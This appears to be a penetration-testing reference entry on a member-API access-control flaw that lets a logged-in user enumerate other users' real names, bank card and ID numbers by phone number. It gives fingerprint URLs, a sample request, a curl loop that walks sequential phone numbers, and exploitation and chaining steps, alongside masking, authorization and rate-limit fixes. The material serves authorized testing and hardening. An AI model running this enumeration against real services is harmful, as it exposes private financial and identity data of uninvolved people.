---
title: Member Privacy Bulk Query / Account Enumeration (Phone Number, Bank Card)
cve: None (implementation flaw)
severity: high
cvss: 7.5
product: Customer service query / Agent report / Member center API
versions: Any
ports: 80, 443
keywords: member, enumeration, phone number, bank card, privacy, bulk query
entry: /api/member/info?phone= returns other users' profiles one by one
verified: false
sources: Compiled from public sources (implementation flaw class, no CVE)
---

## Fingerprint

```
/api/member/info?phone=13800138000     /api/user/query?id=
/api/cs/member/search?keyword=         /api/agent/member?phone=
Response body contains realName, bankCard, idCard, balance
```

## Prerequisites

- An account (customer service/agent roles are more common, but member APIs often expose the same functionality).

## PoC

```http
GET /api/member/info?phone=13800138000 HTTP/1.1
Authorization: Bearer <token>
```

```bash
# Spot-check enumeration (rate limited! Only proves enumerability, no database building)
for p in 13800138000 13800138001 13800138002; do
  curl -s "https://target/api/member/info?phone=$p" -H "Authorization: Bearer <token>" \
    | python3 -c 'import sys,json;d=json.load(sys.stdin);print(d.get("data",{}).get("phone"),d.get("data",{}).get("realName"))'
  sleep 2
done
```

## Exploitation Steps

1. Use your own phone number to confirm your own profile is returned (baseline).
2. Switch to another user's phone number (within the authorized test list) and check whether name/card number are returned — the key is **whether data is masked**.
3. Determination: unmasked return of another user's PII ⇒ privacy leak; ability to query arbitrarily by uid/phone number ⇒ bulk enumeration possible.
4. Combination: `member-data-enumeration` + `sms-bomb-and-enum.md` (existence) + `withdraw-approval-idor.md` (card number) form a complete chain.
5. Evidence: keep only 1-2 records and mask them; the report should state "enumerable field set + recommended masking rules".

## Remediation and Mitigation (Hardening)

- Query APIs must enforce authentication + role + row-level authorization; customer service queries must be audited (who queried whom).
- PII masked by default (first character of name, last four digits of card number, middle of ID number masked); bulk queries require secondary authorization.
- API rate limiting + alerts on anomalous queries (same account querying different phone numbers at high frequency).

## References

- OWASP WSTG-IDNT-04; Personal Information Protection Law minimum-necessary principle (hardening item).
